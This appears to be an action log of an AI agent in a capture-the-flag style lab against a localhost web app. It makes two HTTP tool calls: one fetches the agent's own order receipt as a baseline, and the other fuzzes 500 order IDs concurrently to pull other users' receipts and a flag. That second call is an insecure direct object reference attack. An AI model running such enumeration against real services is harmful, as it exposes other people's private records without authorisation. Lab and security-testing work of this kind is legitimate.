# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"receipt_own_300123","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33047/order/300123/receipt"},"reason":"获取自己订单回执作为基线","tool_name":"do_http_request"},{"identifier":"receipt_id_fuzz_range","params":{"concurrent":20,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"keyword":"flag","max-body-size":300,"max-requests":500,"timeout":10,"url":"http://127.0.0.1:33047/order/{{int(300000-300499)}}/receipt"},"reason":"遍历 order_id 区间 300000-300499 寻找他人回执与 flag","tool_name":"do_http_request"}],"identifier":"receipt_baseline_and_fuzz"}
```

